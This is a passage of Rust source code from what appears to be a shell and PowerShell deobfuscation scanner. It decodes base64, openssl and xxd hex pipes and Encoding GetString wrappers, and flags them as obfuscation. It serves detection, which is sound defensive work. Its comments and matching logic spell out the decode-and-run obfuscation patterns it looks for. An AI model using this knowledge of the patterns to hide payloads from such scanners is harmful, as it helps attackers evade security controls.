                        // Check if wrapped in `Encoding::...GetString(...)`
                        let enc_ctx_start =
                            floor_char_boundary(input, replace_start.saturating_sub(80)).max(i);
                        let enc_slice = &lower[enc_ctx_start..replace_start];
                        if let Some(enc_rel) = enc_slice
                            .rfind("[system.text.encoding]::")
                            .or_else(|| enc_slice.rfind("[text.encoding]::"))
                        {
                            if enc_slice[enc_rel..].contains("getstring(")
                                && replace_end < n
                                && input.as_bytes()[replace_end] == b')'
                            {
                                replace_start = enc_ctx_start + enc_rel;
                                replace_end += 1;
                            }
                        }

                        out.push_str(&input[i..replace_start]);
                        if out.len() + decoded.len() + 2 <= max_len {
                            out.push('"');
                            out.push_str(&escape_dq(&decoded));
                            out.push('"');
                        } else {
                            out.push_str(&input[replace_start..replace_end]);
                        }
                        i = replace_end;
                        continue;
                    }
                }
            }
            out.push_str(&input[i..fb64_abs + 17]);
            i = fb64_abs + 17;
            continue;
        }
        out.push_str(&input[i..]);
        break;
    }

    if found {
        push_unique(signals, ObfuscationKind::Base64Decode);
    }
    out
}

fn decode_posix_base64_pipe(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_b64_bytes: usize,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("base64") {
        return input.to_string();
    }

    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        // Pattern 1: `echo [-n|-e] <b64> | base64 -d` / `printf <b64> | base64 --decode`
        let kw_len = if starts_with_ignore_ascii_case(&input[i..], "echo") {
            Some(4)
        } else if starts_with_ignore_ascii_case(&input[i..], "printf") {
            Some(6)
        } else {
            None
        };
        if let Some(klen) = kw_len {
            let before_ok = i == 0 || !bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + klen < n && bytes[i + klen].is_ascii_whitespace();
            if before_ok && after_ok {
                let mut k = i + klen;
                loop {
                    while k < n && bytes[k].is_ascii_whitespace() {
                        k += 1;
                    }
                    if k + 2 <= n && bytes[k] == b'-' && bytes[k + 1].is_ascii_alphabetic() {
                        while k < n && !bytes[k].is_ascii_whitespace() {
                            k += 1;
                        }
                    } else {
                        break;
                    }
                }
                let b64_parsed = if k < n && (bytes[k] == b'\'' || bytes[k] == b'"') {
                    read_quoted_literal(input, k)
                } else {
                    let start_tok = k;
                    while k < n && !bytes[k].is_ascii_whitespace() && bytes[k] != b'|' {
                        k += 1;
                    }
                    if k > start_tok {
                        Some((input[start_tok..k].to_string(), k))
                    } else {
                        None
                    }
                };
                if let Some((b64_val, after_b64)) = b64_parsed {
                    let mut p = after_b64;
                    while p < n && bytes[p].is_ascii_whitespace() {
                        p += 1;
                    }
                    if p < n && bytes[p] == b'|' {
                        p += 1;
                        while p < n && bytes[p].is_ascii_whitespace() {
                            p += 1;
                        }
                        if let Some(after_b64_cmd) = match_base64_decode_cmd(input, p) {
                            if let Some(decoded) = decode_text_base64(&b64_val, max_b64_bytes, false) {
                                if out.len() + decoded.len() <= max_len {
                                    found = true;
                                    push_unique(decoded_payloads, decoded.clone());
                                    out.push_str(&decoded);
                                    i = after_b64_cmd;
                                    continue;
                                }
                            }
                        }
                    }
                }
            }
        }

        // Pattern 2: `base64 -d <<< <b64>`
        if starts_with_ignore_ascii_case(&input[i..], "base64")
            && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric())
        {
            if let Some(after_cmd) = match_base64_decode_cmd(input, i) {
                let mut p = after_cmd;
                while p < n && bytes[p].is_ascii_whitespace() {
                    p += 1;
                }
                if input[p..].starts_with("<<<") {
                    p += 3;
                    while p < n && bytes[p].is_ascii_whitespace() {
                        p += 1;
                    }
                    let b64_parsed = if p < n && (bytes[p] == b'\'' || bytes[p] == b'"') {
                        read_quoted_literal(input, p)
                    } else {
                        let start_tok = p;
                        while p < n && !bytes[p].is_ascii_whitespace() && bytes[p] != b'|' && bytes[p] != b';' {
                            p += 1;
                        }
                        if p > start_tok {
                            Some((input[start_tok..p].to_string(), p))
                        } else {
                            None
                        }
                    };
                    if let Some((b64_val, after_b64)) = b64_parsed {
                        if let Some(decoded) = decode_text_base64(&b64_val, max_b64_bytes, false) {
                            if out.len() + decoded.len() <= max_len {
                                found = true;
                                push_unique(decoded_payloads, decoded.clone());
                                out.push_str(&decoded);
                                i = after_b64;
                                continue;
                            }
                        }
                    }
                }
            }
        }

        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::Base64Decode);
    }
    out
}

fn match_base64_decode_cmd(input: &str, start: usize) -> Option<usize> {
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut k = if starts_with_ignore_ascii_case(&input[start..], "base64") {
        start + 6
    } else if starts_with_ignore_ascii_case(&input[start..], "openssl") {
        // `openssl base64 -d`
        let mut t = start + 7;
        while t < n && bytes[t].is_ascii_whitespace() {
            t += 1;
        }
        if starts_with_ignore_ascii_case(&input[t..], "base64") {
            t + 6
        } else {
            return None;
        }
    } else {
        return None;
    };

    if k < n && bytes[k].is_ascii_alphanumeric() {
        return None;
    }

    let mut saw_decode_flag = false;
    loop {
        let save = k;
        while k < n && bytes[k].is_ascii_whitespace() {
            k += 1;
        }
        if k < n && bytes[k] == b'-' {
            let flag_start = k;
            while k < n && !bytes[k].is_ascii_whitespace() && bytes[k] != b'|' && bytes[k] != b';' {
                k += 1;
            }
            let flag = &input[flag_start..k];
            if flag == "-d" || flag == "-D" || flag == "--decode" || flag == "-di" || flag == "-id" {
                saw_decode_flag = true;
            }
        } else {
            k = save;
            break;
        }
    }

    if saw_decode_flag { Some(k) } else { None }
}

/// Decodes `echo <hex> | xxd -r -p` / `printf <hex> | xxd -p -r` / `xxd -r -p <<< <hex>`.
fn decode_posix_xxd_hex_pipe(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_bytes: usize,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("xxd") {
        return input.to_string();
    }

    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        let kw_len = if starts_with_ignore_ascii_case(&input[i..], "echo") {
            Some(4)
        } else if starts_with_ignore_ascii_case(&input[i..], "printf") {
            Some(6)
        } else {
            None
        };
        if let Some(klen) = kw_len {
            let before_ok = i == 0 || !bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + klen < n && bytes[i + klen].is_ascii_whitespace();
            if before_ok && after_ok {
                let mut k = i + klen;
                loop {
                    while k < n && bytes[k].is_ascii_whitespace() {
                        k += 1;
                    }
                    if k + 2 <= n && bytes[k] == b'-' && bytes[k + 1].is_ascii_alphabetic() {
                        while k < n && !bytes[k].is_ascii_whitespace() {
                            k += 1;
                        }
                    } else {
                        break;
                    }
                }
                let hex_parsed = if k < n && (bytes[k] == b'\'' || bytes[k] == b'"') {
                    read_quoted_literal(input, k)
                } else {
                    let start_tok = k;
                    while k < n && !bytes[k].is_ascii_whitespace() && bytes[k] != b'|' {
                        k += 1;
                    }
                    (k > start_tok).then(|| (input[start_tok..k].to_string(), k))
                };
                if let Some((hex_val, after_hex)) = hex_parsed {
                    let mut p = after_hex;
                    while p < n && bytes[p].is_ascii_whitespace() {
                        p += 1;
                    }
                    if p < n && bytes[p] == b'|' {
                        p += 1;
                        while p < n && bytes[p].is_ascii_whitespace() {
                            p += 1;
                        }
                        if let Some(after_xxd) = match_xxd_revert_cmd(input, p) {
                            if let Some(decoded) = decode_hex_text(&hex_val, max_bytes) {
                                if out.len() + decoded.len() <= max_len {
                                    found = true;
                                    push_unique(decoded_payloads, decoded.clone());
                                    out.push_str(&decoded);
                                    i = after_xxd;
                                    continue;
                                }
                            }
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::AnsiCQuote);
    }
    out
}

fn match_xxd_revert_cmd(input: &str, start: usize) -> Option<usize> {
    if !starts_with_ignore_ascii_case(&input[start..], "xxd") {
        return None;
    }
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut k = start + 3;
    if k < n && bytes[k].is_ascii_alphanumeric() {
        return None;
    }
    let mut saw_r = false;
    let mut saw_p = false;
    loop {
        let save = k;
        while k < n && bytes[k].is_ascii_whitespace() {
            k += 1;
        }
        if k < n && bytes[k] == b'-' {
            let fstart = k;
            while k < n && !bytes[k].is_ascii_whitespace() && bytes[k] != b'|' && bytes[k] != b';' {
                k += 1;
            }
            let flag = &input[fstart..k];
            if flag == "-r" || flag == "-rp" || flag == "-pr" {
                saw_r = true;
            }
            if flag == "-p" || flag == "-ps" || flag == "-rp" || flag == "-pr" {
                saw_p = true;
            }
        } else {
            k = save;
            break;
        }
    }
    (saw_r && saw_p).then_some(k)
}

fn decode_hex_text(hex: &str, max_bytes: usize) -> Option<String> {
    let cleaned: String = hex.chars().filter(|c| !c.is_ascii_whitespace()).collect();
    if cleaned.len() < 16 || !cleaned.len().is_multiple_of(2) || cleaned.len() / 2 > max_bytes {
        return None;
    }
    let mut raw = Vec::with_capacity(cleaned.len() / 2);
    let b = cleaned.as_bytes();
    let mut i = 0;
    while i < b.len() {
        let hi = (b[i] as char).to_digit(16)?;
        let lo = (b[i + 1] as char).to_digit(16)?;
        raw.push(((hi << 4) | lo) as u8);
        i += 2;
    }
    let text = String::from_utf8(raw).ok()?;
    let printable = text
        .chars()
        .filter(|c| c.is_ascii_graphic() || c.is_ascii_whitespace())
        .count();
    (printable * 10 >= text.chars().count().max(1) * 8).then_some(text)
}

// ============================================================================
// Parsing Helpers
// ============================================================================

pub(crate) fn read_quoted_literal(input: &str, start: usize) -> Option<(String, usize)> {
    const MAX_LITERAL_BYTES: usize = 16_384;
    let bytes = input.as_bytes();
    let n = bytes.len();
    if start >= n || (bytes[start] != b'"' && bytes[start] != b'\'') {
        return None;
    }
    let quote = bytes[start];
    let limit = (start + 1 + MAX_LITERAL_BYTES).min(n);
    let mut out = String::new();
    let mut i = start + 1;
    while i < limit {
        if quote == b'"' && bytes[i] == b'`' && i + 1 < n && bytes[i + 1] == b'"' {
            out.push('"');
            i += 2;
            continue;
        }
        if quote == b'\'' && bytes[i] == b'\'' && i + 1 < n && bytes[i + 1] == b'\'' {
            out.push('\'');
            i += 2;
            continue;
        }
        if bytes[i] == quote {
            return Some((out, i + 1));
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    None
}

/// Precomputed matching parenthesis table built in a single linear pass so lookups are O(1)
/// even on 264 KiB adversarial comments full of unclosed `(`.
struct ParenIndex {
    matches: HashMap<usize, usize>,
}

impl ParenIndex {
    fn build(input: &str) -> Self {
        let mut matches = HashMap::new();
        let mut stack: Vec<usize> = Vec::new();
        let mut in_single = false;
        let mut in_double = false;
        for (i, &b) in input.as_bytes().iter().enumerate() {
            if b == b'\'' && !in_double {
                in_single = !in_single;
            } else if b == b'"' && !in_single {
                in_double = !in_double;
            } else if !in_single && !in_double {
                if b == b'(' {
                    stack.push(i);
                } else if b == b')' {
                    if let Some(open) = stack.pop() {
                        matches.insert(open, i);
                    }
                }
            }
        }
        Self { matches }
    }

    fn close_of(&self, open_idx: usize) -> Option<usize> {
        self.matches.get(&open_idx).copied()
    }
}

fn escape_dq(s: &str) -> String {
    s.replace('"', "`\"")
}

fn whitespace_token_spans(s: &str) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    let bytes = s.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    while i < n {
        while i < n && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= n {
            break;
        }
        let start = i;
        while i < n && !bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        spans.push((start, i));
    }
    spans
}
